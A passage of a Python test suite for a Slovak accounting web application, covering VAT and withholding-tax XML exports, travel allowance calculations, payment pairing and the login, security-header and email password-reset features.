    assert C.post(V + "/year-open/reversal").status_code == 400 and C.get(V + "/year-open/reversal").json()["doc"]["number"] == d["number"]
    # porovnanie období: 2062 proti 2061, bez uzávierkových zápisov
    cmp = C.get(V + "/reports/compare?a_from=2062-01-01&a_to=2062-12-31&b_from=2061-01-01&b_to=2061-12-31").json()
    r602 = next(r for r in cmp["rows"] if r["account"] == "602")
    assert (r602["a"], r602["b"], r602["diff"], r602["pct"]) == (1650.0, 90.0, 1560.0, 1733.3)
    assert cmp["summary"]["revenue"]["a"] == 1657.0 and cmp["summary"]["cost"]["a"] == 260.0 and cmp["summary"]["result"] == {"a": 1397.0, "b": 90.0, "diff": 1307.0}


def test_additional_vat_return_xml_rows_36_37_and_date_of_discovery():
    """Dodatočné priznanie: riadky 01-35 v plnej výške, r. 36 = rozdiel oproti stavu pri uzavretí, r. 37 = suma na vysporiadanie."""
    import re as _re
    r = C.post("/api/v1/companies", json={"name": "Dodatočná s. r. o.", "ico": "55667788", "dic": "2120000077", "ic_dph": "SK2120000077", "vat_payer": 1, "year": 2025})
    cid = r.json()["id"]; V = f"/api/v1/c/{cid}"
    def fp(num, base, day):
        d = C.post(V + "/documents", json={"kind": "FP", "ext_number": num, "vs": num, "date_issue": day, "date_tax": day, "partner": "Dodávateľ X",
                                           "lines": [{"account": "518", "base": base, "vat_code": "N23"}], "post": True})
        assert d.status_code == 200, d.text
    def fv(num, base, day):
        d = C.post(V + "/documents", json={"kind": "FV", "ext_number": num, "vs": num, "date_issue": day, "date_tax": day, "partner": "Odberateľ Y",
                                           "lines": [{"account": "602", "base": base, "vat_code": "V23"}], "post": True})
        assert d.status_code == 200, d.text
    fv("V1", 1000, "2025-03-10"); fp("P1", 200, "2025-03-12")
    res0 = C.get(V + "/vat/2025-03").json()["dph"]["result"]
    assert C.get(V + "/vat/2025-03/dph.xml?kind=D&found=2025-05-02").status_code == 400            # obdobie ešte nebolo uzavreté
    assert C.post(V + "/vat/2025-03/close").status_code == 200
    assert C.post(V + "/vat/2025-03/reopen").status_code == 200
    fp("P2", 2000, "2025-03-20")                                                                   # zabudnutá faktúra: z povinnosti nadmerný odpočet
    v = C.get(V + "/vat/2025-03").json(); res1 = v["dph"]["result"]; add = v["lock"]["additional"]
    assert res1 < 0 < res0 and add["r36"] == round(res1 - res0, 2) and add["r37"] == add["r36"] and add["filed_result"] == res0
    assert C.get(V + "/vat/2025-03/dph.xml?kind=D").status_code == 400 and C.get(V + "/vat/2025-03/dph.xml?kind=D&found=2025-03-31").status_code == 400
    x = C.get(V + "/vat/2025-03/dph.xml?kind=D&found=2025-05-02")
    assert x.status_code == 200 and "DPH_DODATOCNE" in x.headers["content-disposition"]
    t = x.text
    def val(tag):
        m = _re.search(rf"<{tag}>([^<]*)</{tag}>", t); return m.group(1) if m else None
    assert val("ddp") == "1" and val("rdp") == "0" and val("datumZisteniaDdp") == "02.05.2025"
    assert float(val("r36")) == add["r36"] and float(val("r37")) == add["r36"] and float(val("r33")) == -res1 and val("r32") is None
    t = C.get(V + "/vat/2025-03/dph.xml?kind=D&found=2025-05-02&settle=-100").text
    assert float(val("r37")) == -100.0 and float(val("r36")) == add["r36"]
    t = C.get(V + "/vat/2025-03/dph.xml").text                                                     # riadne priznanie ostáva bez r. 36 a 37
    assert val("rdp") == "1" and val("r36") is None and val("datumZisteniaDdp") is None
    assert C.post(V + "/vat/2025-03/close").status_code == 200                                     # po podaní: nový posledný známy stav
    assert C.get(V + "/vat/2025-03").json()["lock"]["additional"]["r36"] == 0.0


def test_withholding_notice_ozn4311_xml_follows_the_filed_samples():
    """Oznámenie § 43 ods. 11: súhrnné riadky, strany A a B a poradie prvkov zhodné so súbormi uloženými z formulára FS."""
    import json as _json, re as _re, pathlib as _pl
    tags = _json.loads((_pl.Path(__file__).parent / "data" / "ozn4311_tags.json").read_text())
    seq = lambda x: _re.findall(r"<(/?[A-Za-z_0-9]+)[ >]", x.split("?>", 1)[1])
    cid = C.post("/api/v1/companies", json={"name": "Oznamovacia s. r. o.", "ico": "44556677", "dic": "2120000088", "vat_payer": 0, "year": 2026,
                                            "street": "Hlavná", "street_no": "12/3", "zip": "811 01", "city": "Bratislava", "signer": "Test Tester"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    assert C.post(V + "/entries", json={"date": "2026-01-01", "md": "221", "d": "428", "amount": 50000}).status_code == 200
    r = C.post(V + "/dividends", json={"profit_year": 2025, "decided": "2026-07-10", "paid": "2026-07-20", "post": True, "recipients": [
        {"name": "Ján Vzorový", "kind": "fo", "amount": 10000}, {"name": "Eva Zahraničná", "kind": "fo", "amount": 2000, "rate": 10},
        {"name": "Offshore Holding Ltd", "kind": "ns", "amount": 1000}, {"name": "Materská a. s.", "kind": "po", "amount": 5000}]})
    assert r.status_code == 200, r.text
    assert C.get(V + "/export/ozn4311.xml?year=2026&month=6").status_code == 400                     # v júni sa nič nevyplatilo
    n = C.get(V + "/withholding-notice?year=2026&month=7").json()
    assert n["rows"]["01"] == {"withheld": 900.0, "remitted": 0.0} and n["rows"]["03"]["withheld"] == 350.0 and n["deadline"] == "2026-08-15"
    assert len(n["a"]) == 2 and len(n["b"]) == 1 and n["a"][0]["missing"] == ["birth", "street", "city", "zip"] and any("Odvod dane" in w for w in n["warnings"])
    from app import db as _db
    pid = {p["name"]: p["id"] for p in _db.q("SELECT id, name FROM partners WHERE company_id=?", (cid,))}
    assert C.put(V + f"/partners/{pid['Ján Vzorový']}/person", json={"birth_no": "123"}).status_code == 400
    assert C.put(V + f"/partners/{pid['Ján Vzorový']}/person", json={"birth_no": "800101/1234", "street": "Dlhá", "street_no": "5", "zip": "90001", "city": "Modra"}).status_code == 200
    assert C.put(V + f"/partners/{pid['Eva Zahraničná']}/person", json={"resident": False, "birth_date": "1980-02-03", "street": "Lange Gasse", "street_no": "7", "zip": "1010",
                                                                       "city": "Wien", "country_code": "at", "tax_id": "AT-123", "confirm": True}).status_code == 200
    assert C.put(V + f"/partners/{pid['Offshore Holding Ltd']}/person", json={"resident": False, "legal_name": "Offshore Holding Ltd", "street": "Main St", "street_no": "1",
                                                                             "zip": "0000", "city": "Road Town", "country_code": "VG", "country_name": "Britské Panenské ostrovy"}).status_code == 200
    assert all("person" not in p for p in C.get(V + "/lookups").json()["partners"])                  # osobné údaje nie sú v číselníkoch
    assert C.post(V + "/entries", json={"date": "2026-08-05", "md": "342", "d": "221", "amount": 1250}).status_code == 200
    n = C.get(V + "/withholding-notice?year=2026&month=7&prepared=2026-08-06").json()
    assert n["rows"] == {"01": {"withheld": 700.0, "remitted": 700.0}, "01a": {"withheld": 700.0, "remitted": 700.0}, "02": {"withheld": 200.0, "remitted": 200.0},
                         "03": {"withheld": 350.0, "remitted": 350.0}, "04": {"withheld": 1250.0, "remitted": 1250.0}}
    assert not n["warnings"] and [i["name"] for i in n["a"]] == ["Ján Vzorový"] and [i["row"] for i in n["b"]] == ["02", "03"]
    x = C.get(V + "/export/ozn4311.xml?year=2026&month=7&prepared=2026-08-06")
    assert x.status_code == 200 and "OZN4311_202607" in x.headers["content-disposition"]
    t = x.text
    pa = t[t.index("<prilohaA>"):t.index("</prilohaA>")]
    assert "<rodneCislo>8001011234</rodneCislo>" in pa and "<sumaZdanPrijmu>10000.00</sumaZdanPrijmu>" in pa and "<sadzbaDane>7</sadzbaDane>" in pa
    assert "<datumUhrady>20.07.2026</datumUhrady>" in pa and "<datumOdvedenia>05.08.2026</datumOdvedenia>" in pa and "<psc>81101</psc>" in t
    assert "<mesiac>7</mesiac>" in t and "<den>06</den>" in t and "<pocetStrPrilohyA>1</pocetStrPrilohyA>" in t and "<pocetStrPrilohyB>2</pocetStrPrilohyB>" in t
    pb = t[t.index("<prilohaB>"):t.index("</prilohaB>")]
    assert "<odsEbod9>1</odsEbod9>" in pb and "<odsEbod3>0</odsEbod3>" in pb and "<identifikacneCislo>AT-123</identifikacneCislo>" in pb
    assert "<kodStatu>AT</kodStatu>" in pb and "<stat>Rakúsko</stat>" in pb and "<ziadamVydaniePotvrdenia>1</ziadamVydaniePotvrdenia>" in pb and "<datumNarodenia>03.02.1980</datumNarodenia>" in pb
    assert "<riadok>Offshore Holding Ltd</riadok>" in t.split("<prilohaB>")[2] and "<zPrijmDan03>" in t
    # poradie prvkov: hlavička ako vo vzore bez príloh, strana A ako vo vzore A, strana B ako vo vzore B
    s = seq(t)
    head = lambda q: q[:q.index("telo")]
    assert head(s) == head(tags["none"]) == head(tags["a"])
    cut = lambda q, tag: q[q.index(tag):q.index("/" + tag) + 1]
    assert cut(s, "prilohaA") == cut(tags["a"], "prilohaA") and cut(s, "prilohaB") == cut(tags["b"], "prilohaB")
    # iná zrazená daň rezidentom (napr. autorské honoráre) ide len do r. 01; oprava oznámenia nesie deň pôvodného podania
    n = C.get(V + "/withholding-notice?year=2026&month=7&other_withheld=332.5&other_remitted=332.5&correction=1&original_date=2026-08-06").json()
    assert n["rows"]["01"]["withheld"] == 1032.5 and n["rows"]["01a"]["withheld"] == 700.0 and n["rows"]["04"]["withheld"] == 1582.5
    t = C.get(V + "/export/ozn4311.xml?year=2026&month=7&correction=1&original_date=2026-08-06").text
    assert "<dovodDoplnenia>1</dovodDoplnenia>" in t and "<datumPovodne>06.08.2026</datumPovodne>" in t
    t = C.get(V + "/export/ozn4311.xml?year=2026&month=7&remitted=2026-08-10").text
    assert t.count("<datumOdvedenia>10.08.2026</datumOdvedenia>") == 3


def test_additional_control_statement_and_ec_sales_list_from_the_filed_snapshot():
    """Dodatočný KV: zrušený alebo zmenený riadok s kódom opravy 1, nový alebo správny s kódom 2. Dodatočný SV: len zmenené údaje."""
    import pathlib, re as _re
    import pytest
    cid = C.post("/api/v1/companies", json={"name": "Dodatočný KV s. r. o.", "ico": "55667799", "dic": "2120000099", "ic_dph": "SK2120000099", "vat_payer": 1, "year": 2025}).json()["id"]
    V = f"/api/v1/c/{cid}"
    def doc(kind, num, base, day, partner, code, acct):
        d = C.post(V + "/documents", json={"kind": kind, "ext_number": num, "vs": num, "date_issue": day, "date_tax": day, "partner": partner,
                                           "lines": [{"account": acct, "base": base, "vat_code": code}], "post": True})
        assert d.status_code == 200, d.text
        return d.json()["id"]
    odb, dod, at = {"name": "Odberateľ KV", "ic_dph": "SK2020000011"}, {"name": "Dodávateľ KV", "ic_dph": "SK2020000012"}, {"name": "Kunde GmbH", "ic_dph": "ATU12345678", "country": "AT"}
    doc("FV", "V1", 1000, "2025-03-05", odb, "V23", "602")
    wrong = doc("FP", "P1", 200, "2025-03-06", dod, "N23", "518")
    doc("FV", "V2", 500, "2025-03-07", at, "VEUS", "602")
    assert C.get(V + "/vat/2025-03/kv.xml?kind=D").status_code == 400                               # nič nebolo podané
    assert C.post(V + "/vat/2025-03/close").status_code == 200
    lk = C.get(V + "/vat/2025-03").json()["lock"]
    assert lk["additional_kv"] == 0 and lk["additional_sv"] == 0
    assert C.post(V + "/vat/2025-03/reopen").status_code == 200
    assert C.get(V + "/vat/2025-03/kv.xml?kind=D").status_code == 400 and C.get(V + "/vat/2025-03/sv.xml?kind=D").status_code == 400      # bez rozdielu
    # oprava: prijatá faktúra mala základ 250, pribudla zabudnutá vystavená faktúra a služba do Rakúska bola 800
    assert C.post(V + f"/documents/{wrong}/unpost").status_code == 200 and C.delete(V + f"/documents/{wrong}").status_code == 200
    doc("FP", "P1", 250, "2025-03-06", dod, "N23", "518")
    doc("FV", "V3", 100, "2025-03-20", odb, "V23", "602")
    doc("FV", "V4", 300, "2025-03-21", at, "VEUS", "602")
    lk = C.get(V + "/vat/2025-03").json()["lock"]
    assert lk["additional_kv"] == 3 and lk["additional_sv"] == 1
    x = C.get(V + "/vat/2025-03/kv.xml?kind=D")
    assert x.status_code == 200 and "KV_DODATOCNY" in x.headers["content-disposition"] and "<Druh>D</Druh>" in x.text
    rows = _re.findall(r"<(A1|B2) ([^/]*)/>", x.text)
    assert [(t, _re.search(r'F="([^"]*)"', a).group(1), _re.search(r' Z="([^"]*)"', a).group(1), _re.search(r'KOpr="(\d)"', a).group(1)) for t, a in rows] == \
        [("A1", "V3", "100", "2"), ("B2", "P1", "200", "1"), ("B2", "P1", "250", "2")]
    assert not _kv_errors(x.text), _kv_errors(x.text)
    assert "KOpr" not in C.get(V + "/vat/2025-03/kv.xml").text and "<Druh>O</Druh>" in C.get(V + "/vat/2025-03/kv.xml?kind=O").text
    s = C.get(V + "/vat/2025-03/sv.xml?kind=D")
    assert s.status_code == 200 and "<dodatocny>1</dodatocny>" in s.text and "<riadny>0</riadny>" in s.text
    assert "<idCislo>U12345678</idCislo>" in s.text and "<hodnota>800</hodnota>" in s.text and "<kod>2</kod>" in s.text and "<celkovaHodnota>800</celkovaHodnota>" in s.text
    # po podaní a novom uzavretí je základom nový stav: ďalší dodatočný výkaz nesie len nové zmeny
    assert C.post(V + "/vat/2025-03/close").status_code == 200 and C.get(V + "/vat/2025-03").json()["lock"]["additional_kv"] == 0
    from app import vat as _vat, db as _db
    # súhrnný výkaz: údaj, ktorý zanikol, ide s hodnotou 0; pri oprave kódu má storno riadok kód 0
    _db.run("UPDATE vat_filings SET summary=json_set(summary, '$.sv_records', json(?)) WHERE company_id=? AND period='2025-03'",
            ('[{"stat":"AT","id":"U12345678","kod":"1","hodnota":800},{"stat":"CZ","id":"99999999","kod":"","hodnota":120}]', cid))
    rec = _vat.sv_additional(cid, "2025-03")["records"]
    assert [(r["stat"], r["id"], r["kod"], r["hodnota"], r["change"]) for r in rec] == \
        [("AT", "U12345678", "0", 0, "storno"), ("AT", "U12345678", "2", 800, "new"), ("CZ", "99999999", "", 0, "storno")]
    _db.run("UPDATE vat_filings SET summary='{\"kv\": {}, \"sv\": 0}' WHERE company_id=? AND period='2025-03'", (cid,)); _db.commit()      # stav uložený staršou verziou
    assert C.get(V + "/vat/2025-03").json()["lock"]["additional_kv"] is None and C.post(V + "/vat/2025-03/reopen").status_code == 200
    assert C.get(V + "/vat/2025-03/kv.xml?kind=D").status_code == 400


def test_travel_extras_countries_pocket_money_agreed_amounts_and_flat_rate():
    """Cestovné náhrady: viac krajín v dni (§ 13 ods. 5), vreckové do 40 % (§ 14), náhrady nad rámec zákona (§ 9) a paušál (§ 34)."""
    calc = lambda **kw: C.post(U + "/trips/calc", json=kw)
    # 10. 12.: SR do 06:00, Rakúsko 06:00 - 10:00 (4 h), Nemecko od 10:00 (14 h) -> deň patrí Nemecku; 11. 12.: Nemecko do 08:00 (8 h), Česko 08:00 - 18:00 (10 h)
    f = {"country": "Rakúsko", "rate": 45, "currency": "EUR", "out": "2026-12-10 06:00", "back": "2026-12-11 18:00", "pocket_pct": 40,
         "legs": [{"from": "2026-12-10 10:00", "country": "Nemecko", "rate": 45, "currency": "EUR"}, {"from": "2026-12-11 08:00", "country": "Česko", "rate": 600, "currency": "CZK", "fx": 25}]}
    c = calc(start="2026-12-10 05:00", end="2026-12-11 19:00", foreign=f).json()
    assert [(d["country"], d["hours_abroad"], d["abroad"], d["currency"], d["abroad_eur"]) for d in c["days"]] == [("Nemecko", 18.0, 45.0, "EUR", 45.0), ("Česko", 18.0, 600.0, "CZK", 24.0)]
    assert c["abroad_by_currency"] == {"EUR": 45.0, "CZK": 600.0} and c["meal_abroad"] == 69.0 and c["currency"] == "EUR" and c["countries"] == ["Nemecko", "Česko"]
    assert c["pocket"] == 27.6 and c["over"] == 0.0 and c["taxable"] == 27.6 and c["total"] == 96.6       # vreckové 40 % z 45 a z 24
    # rovnaký počet hodín v dvoch krajinách: výhodnejšie stravné (Nemecko 45 EUR oproti Česku 24 EUR)
    tie = calc(start="2026-12-10 00:00", end="2026-12-10 23:59", foreign={"country": "Česko", "rate": 600, "currency": "CZK", "fx": 25, "out": "2026-12-10 02:00", "back": "2026-12-10 22:00",
                                                                           "legs": [{"from": "2026-12-10 12:00", "country": "Nemecko", "rate": 45, "currency": "EUR"}]}).json()
    assert tie["days"][0]["country"] == "Nemecko" and tie["days"][0]["abroad"] == 45.0
    assert calc(start="2026-12-10 05:00", end="2026-12-11 19:00", foreign={**f, "legs": [{"from": "2026-12-12 10:00", "country": "X", "rate": 10}]}).status_code == 400
    # vreckové 50 %: 40 % je vreckové, zvyšných 10 % náhrada nad rámec zákona; krátenie stravného za jedlo vreckové nemení
    p = calc(start="2026-12-10 05:00", end="2026-12-10 23:00", meals={"2026-12-10": "O"}, foreign={"country": "Rakúsko", "rate": 45, "out": "2026-12-10 06:00", "back": "2026-12-10 22:00", "pocket_pct": 50}).json()
    assert p["days"][0]["abroad"] == 27.0 and p["pocket"] == 18.0 and p["over"] == 4.5 and p["taxable"] == 22.5
    # dohodnuté vyššie stravné o 20 % a iná náhrada 10 EUR: 14,60 + 2,92 + 10
    o = calc(start="2026-12-10 06:00", end="2026-12-10 20:00", extras={"over_pct": 20, "over_amount": 10}).json()
    assert o["meal_home"] == 14.6 and o["over"] == 12.92 and o["over_account"] == "528" and o["total"] == 27.52 and o["taxable"] == 12.92
    # paušál namiesto výpočtu po dňoch; výpočet podľa zákona ostáva na porovnanie
    fl = calc(start="2026-12-10 06:00", end="2026-12-10 20:00", extras={"flat": 12}).json()
    assert fl["meal_home"] == 12.0 and fl["flat"] == 12.0 and fl["statutory"]["meal_home"] == 14.6 and fl["total"] == 12.0 and fl["taxable"] == 0.0
    assert calc(start="2026-12-10 06:00", end="2026-12-10 20:00", extras={"over_pct": -5}).status_code == 400
    # uloženie, PDF a zaúčtovanie: vreckové na 512, náhrada nad rámec zákona na 528
    body = {"person": "Jana Cestovná", "account": "333", "place": "Viedeň", "purpose": "veľtrh", "start": "2026-12-10 05:00", "end": "2026-12-10 23:00",
            "foreign": {"country": "Rakúsko", "rate": 45, "out": "2026-12-10 06:00", "back": "2026-12-10 22:00", "pocket_pct": 40}, "extras": {"over_amount": 15}}
    t = C.post(U + "/trips", json=body).json()
    assert t["extras"] == {"over_amount": 15} and t["calc"]["pocket"] == 18.0 and t["calc"]["over"] == 15.0 and t["calc"]["total"] == 78.0
    pdf = C.get(U + f"/trips/{t['id']}/statement.pdf")
    assert pdf.status_code == 200
    from pypdf import PdfReader
    import io as _io
    txt = " ".join(PdfReader(_io.BytesIO(pdf.content)).pages[0].extract_text().split())
    assert "Vreckové 40 % zahraničného stravného" in txt and "Náhrady nad rámec zákona" in txt and "Zdaniteľný príjem zo závislej činnosti: 33,00 EUR" in txt
    posted = C.post(U + f"/trips/{t['id']}/post").json()
    ents = C.get(U + f"/documents/{posted['doc_id']}").json()["entries"]
    assert sorted((e["md"], e["amount"]) for e in ents) == [("512", 18.0), ("512", 45.0), ("528", 15.0)] and all(e["d"] == "333" for e in ents)


def test_payment_document_rows_carry_pairing_with_open_items():
    """Výpis, pokladnica a interný doklad: pri riadku je vidno, s ktorou faktúrou sa páruje, a riadok na 395 ponúkne otvorenú položku v rovnakej sume."""
    A = f"/api/v1/c/{C.post('/api/v1/demo').json()['id']}"
    mk = lambda ext, vs, amt: C.post(A + "/documents", json={"kind": "FP", "partner": {"name": "Párový dodávateľ, s. r. o."}, "ext_number": ext, "vs": vs, "date_issue": "2026-12-01",
                                                             "date_tax": "2026-12-01", "lines": [{"account": "518", "base": amt}], "post": True}).json()
    f1, f2 = mk("PA-1", "5550001", 120), mk("PA-2", "5550002", 333.33)
    doc = C.post(A + "/documents", json={"kind": "ID", "date_issue": "2026-12-05", "text": "Úhrady"}).json()
    row = lambda md, d, amt, **kw: C.post(A + "/entries", json={"doc_id": doc["id"], "date": "2026-12-05", "md": md, "d": d, "amount": amt, "text": "úhrada", **kw}).json()
    a = row("321", "221", 120, partner_id=f1["partner_id"], ref="5550001")
    b = row("395", "221", 333.33)
    c = row("321", "221", 50, partner_id=f1["partner_id"], ref="9999")
    e = row("321", "221", 10)
    P = {x["id"]: x["pair"] for x in C.get(A + f"/documents/{doc['id']}").json()["entries"]}
    assert P[a["id"]]["state"] == "paired" and P[a["id"]]["doc_number"] == f1["number"] and P[a["id"]]["doc_id"] == f1["id"]
    assert P[b["id"]]["state"] == "unmatched" and P[b["id"]]["side"] == "md" and [x["doc_number"] for x in P[b["id"]]["candidates"]] == [f2["number"]]
    assert P[c["id"]]["state"] == "no_invoice" and P[e["id"]]["state"] == "incomplete"
    # výber kandidáta = jedna oprava riadku: účet, partner a symbol položky
    k = P[b["id"]]["candidates"][0]
    assert C.patch(A + f"/entries/{b['id']}", json={"md": k["account"], "partner_id": k["partner_id"], "ref": k["ref"]}).status_code == 200
    assert {x["id"]: x["pair"] for x in C.get(A + f"/documents/{doc['id']}").json()["entries"]}[b["id"]]["doc_number"] == f2["number"]
    assert "pair" not in C.get(A + f"/documents/{f1['id']}").json()["entries"][0]      # faktúra sama párovanie nenesie


def test_server_mode_requires_login_before_the_first_user_and_marks_the_cookie_secure(monkeypatch):
    """Režim servera (DENNIK_SERVER=1): bez používateľov nie je program otvorený, prvého správcu zakladá príkaz na serveri,
    cookie relácie je Secure aj za proxy (program sám vidí http) a odpovede nesú bezpečnostné hlavičky."""
    from app import auth as _auth, db as _db
    sys_path = str(pathlib.Path(__file__).resolve().parent.parent / "tools")
    import importlib.util
    spec = importlib.util.spec_from_file_location("admin_tool", sys_path + "/admin.py"); admin_tool = importlib.util.module_from_spec(spec); spec.loader.exec_module(admin_tool)
    assert not _auth.has_users(), "test predpokladá databázu bez používateľov"
    cid = C.post("/api/v1/demo").json()["id"]; A = f"/api/v1/c/{cid}"
    assert C.get(A + "/lookups").status_code == 200 and C.get("/api/v1/me").json()["mode"] == "single"      # bežné spustenie: jeden používateľ
    monkeypatch.setenv("DENNIK_SERVER", "1")
    from fastapi.testclient import TestClient
    from app.main import app as _app
    s = TestClient(_app)
    try:
        me = s.get("/api/v1/me").json()
        assert me["mode"] == "login" and me["setup"] is True and me["user"] is None
        assert s.get(A + "/lookups").status_code == 401 and s.get("/api/v1/companies").status_code == 401
        assert s.post("/api/v1/users", json={"login": "utocnik", "name": "X", "password": "heslo-dlhe-123"}).status_code == 401      # z obrazovky sa prvý správca nezaloží
        assert s.post("/api/v1/demo").status_code == 401 and s.get("/docs").status_code == 401
        h = s.get("/api/v1/health")
        assert h.status_code == 200 and h.json()["ok"] is True and h.headers["strict-transport-security"].startswith("max-age=") \
            and h.headers["x-frame-options"] == "SAMEORIGIN" and h.headers["x-content-type-options"] == "nosniff"
        u = admin_tool.create("spravca", "Správca Servera", "heslo-dlhe-12345")
        assert u["admin"] and s.get("/api/v1/me").json()["setup"] is False
        assert s.post("/api/v1/login", json={"login": "spravca", "password": "zle-heslo-000"}).status_code == 401
        r = s.post("/api/v1/login", json={"login": "spravca", "password": "heslo-dlhe-12345"})
        assert r.status_code == 200 and "secure" in r.headers["set-cookie"].lower() and "httponly" in r.headers["set-cookie"].lower()
        s.cookies.set(_auth.COOKIE, r.cookies.get(_auth.COOKIE) or r.headers["set-cookie"].split("=", 1)[1].split(";")[0])       # klient testu ide cez http, Secure cookie by sám neposlal
        assert s.get("/api/v1/me").json()["user"]["login"] == "spravca" and s.get(A + "/lookups").status_code == 200
        assert admin_tool.email("spravca", "Spravca@Example.sk")["email"] == "spravca@example.sk" and admin_tool.email("spravca", "-")["email"] is None
        admin_tool.passwd("spravca", "nove-heslo-67890")
        assert s.get(A + "/lookups").status_code == 401                                # nové heslo odhlási všetky zariadenia
        assert s.post("/api/v1/login", json={"login": "spravca", "password": "nove-heslo-67890"}).status_code == 200
    finally:
        _db.run("DELETE FROM sessions"); _db.run("DELETE FROM user_company"); _db.run("DELETE FROM users"); _db.commit()
        monkeypatch.delenv("DENNIK_SERVER", raising=False)
    assert C.get("/api/v1/me").json()["mode"] == "single"       # bez premennej a bez používateľov ostáva program ako doteraz


def test_new_device_code_and_forgotten_password_by_email(monkeypatch, tmp_path):
    """E-maily z programu (tu do priečinka): bez nastavenia sa nič nemení; s nastavením si prihlásenie z neznámeho prehliadača
    vypýta kód z e-mailu raz a prehliadač si zapamätá; zabudnuté heslo ide cez jednorazový odkaz a neprezradí, či účet existuje."""
    import re as _re
    from email import message_from_bytes, policy
    from app import auth as _auth, db as _db, mailer as _mailer
    assert not _auth.has_users(), "test predpokladá databázu bez používateľov"
    out = tmp_path / "posta"

    def mails():
        return [message_from_bytes(p.read_bytes(), policy=policy.default) for p in sorted(out.glob("*.eml"))] if out.exists() else []

    def body(m):
        return m.get_content()
    try:
        boss = C.post("/api/v1/users", json={"login": "veduca", "name": "Vedúca Kancelárie", "password": "dlhe-heslo-111", "email": "Veduca@Example.SK"}).json()
        assert boss["admin"] == 1 and boss["email"] == "veduca@example.sk"
        a = client()
        # bez nastavenej pošty: prihlásenie len heslom ako doteraz, zabudnuté heslo nič neposiela a na obrazovke sa neponúka
        assert C.get("/api/v1/me").json()["mail"] is False
        assert a.post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"}).json()["login"] == "veduca"
        assert a.post("/api/v1/password/forgot", json={"login": "veduca"}).json() == {"ok": True} and not mails()
        assert a.post("/api/v1/users", json={"login": "druhy", "name": "Druhý", "password": "heslo-druhy-123", "email": "veduca@example.sk"}).status_code == 400    # adresa je jedinečná
        assert a.post("/api/v1/users", json={"login": "druhy", "name": "Druhý", "password": "heslo-druhy-123", "email": "nie-adresa"}).status_code == 400
        kl = a.post("/api/v1/users", json={"login": "klientka", "name": "Klientka Bez Adresy", "password": "heslo-klientka-1"}).json()
        assert kl["email"] is None
        # pošta zapnutá
        monkeypatch.setenv("DENNIK_MAIL_DIR", str(out)); monkeypatch.setenv("DENNIK_MAIL_FROM", "Portál <portal@example.sk>"); monkeypatch.setenv("DENNIK_URL", "https://portal.example.sk")
        assert C.get("/api/v1/me").json()["mail"] is True and a.get("/api/v1/mail").json()["configured"] is True
        assert a.post("/api/v1/mail/test", json={}).json()["to"] == "veduca@example.sk" and len(mails()) == 1
        info = a.get("/api/v1/mail").json()
        assert info["last"]["ok"] is True and info["last"]["to"] == "v***a@example.sk" and "password" not in json.dumps(info).lower()
        # nový prehliadač: heslo sedí, relácia ešte nie je; kód príde e-mailom
        b = client()
        r = b.post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"})
        assert r.status_code == 200 and r.json() == {"step": "code", "to": "v***a@example.sk", "minutes": 10}
        assert b.get("/api/v1/me").json()["user"] is None and b.get("/api/v1/companies").status_code == 401
        m = mails()[-1]
        code = _re.search(r"Kód na prihlásenie: (\d{6})", body(m)).group(1)
        assert m["To"] == "veduca@example.sk" and "portal@example.sk" in m["From"] and code not in m["Subject"] and "Sign-in code: " + code in body(m)
        wrong = "000000" if code != "000000" else "111111"
        assert b.post("/api/v1/login/code", json={"code": wrong}).status_code == 401
        assert client().post("/api/v1/login/code", json={"code": code}).status_code == 410            # kód bez rozpracovaného prihlásenia v tom istom prehliadači neplatí
        r = b.post("/api/v1/login/code", json={"code": " " + code[:3] + " " + code[3:]})            # medzery z e-mailu nevadia
        assert r.status_code == 200 and r.json()["login"] == "veduca" and b.get("/api/v1/me").json()["user"]["login"] == "veduca"
        assert b.cookies.get(_auth.DEVICE_COOKIE) and "httponly" in r.headers["set-cookie"].lower()
        assert b.post("/api/v1/login/code", json={"code": code}).status_code == 410                   # kód je jednorazový
        n = len(mails())
        # ten istý prehliadač nabudúce: bez kódu
        b.post("/api/v1/logout")
        assert b.post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"}).json()["login"] == "veduca" and len(mails()) == n
        assert [u for u in b.get("/api/v1/users").json() if u["login"] == "veduca"][0]["devices"] == 1
        # používateľ bez adresy: len heslo (správca to vidí v zozname), zabudnuté heslo mu nič nepošle
        k = client()
        assert k.post("/api/v1/login", json={"login": "klientka", "password": "heslo-klientka-1"}).json()["login"] == "klientka"
        assert k.post("/api/v1/password/forgot", json={"login": "klientka"}).json() == {"ok": True} and len(mails()) == n
        # päť zlých kódov: prihlásenie treba začať znova
        c5 = client()
        assert c5.post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"}).json()["step"] == "code"
        good = _re.search(r"Kód na prihlásenie: (\d{6})", body(mails()[-1])).group(1)
        bad = "000000" if good != "000000" else "111111"
        assert [c5.post("/api/v1/login/code", json={"code": bad}).status_code for _ in range(5)] == [401, 401, 401, 401, 410]
        assert c5.post("/api/v1/login/code", json={"code": good}).status_code == 410 and c5.get("/api/v1/me").json()["user"] is None
        _db.run("DELETE FROM audit WHERE action='login-refused'"); _db.commit()
        # správca zabudne zariadenia: kód sa pýta znova
        uid = boss["id"]
        assert b.patch(f"/api/v1/users/{uid}", json={"forget_devices": True}).status_code == 200
        b.post("/api/v1/logout")
        assert b.post("/api/v1/login", json={"login": "veduca", "password": "dlhe-heslo-111"}).json()["step"] == "code"
        # zabudnuté heslo: rovnaká odpoveď pre známy aj neznámy účet, odkaz len známemu; podľa mena aj podľa adresy
        n = len(mails()); f = client()
        assert f.post("/api/v1/password/forgot", json={"login": "nikto-taky"}).json() == {"ok": True} and len(mails()) == n
        assert f.post("/api/v1/password/forgot", json={"login": "VEDUCA@example.sk"}).json() == {"ok": True} and len(mails()) == n + 1
        link = _re.search(r"https://portal\.example\.sk/#reset=([\w-]+)", body(mails()[-1]))
        assert link and mails()[-1]["To"] == "veduca@example.sk"
        assert f.post("/api/v1/password/reset", json={"token": "x" * 43, "password": "nove-heslo-22222"}).status_code == 400
        assert f.post("/api/v1/password/reset", json={"token": link.group(1), "password": "kratke"}).status_code == 400       # krátke heslo odkaz nespotrebuje
        r = f.post("/api/v1/password/reset", json={"token": link.group(1), "password": "nove-heslo-22222"})
        assert r.status_code == 200 and r.json()["login"] == "veduca" and f.get("/api/v1/me").json()["user"]["login"] == "veduca"   # po novom hesle je hneď prihlásený
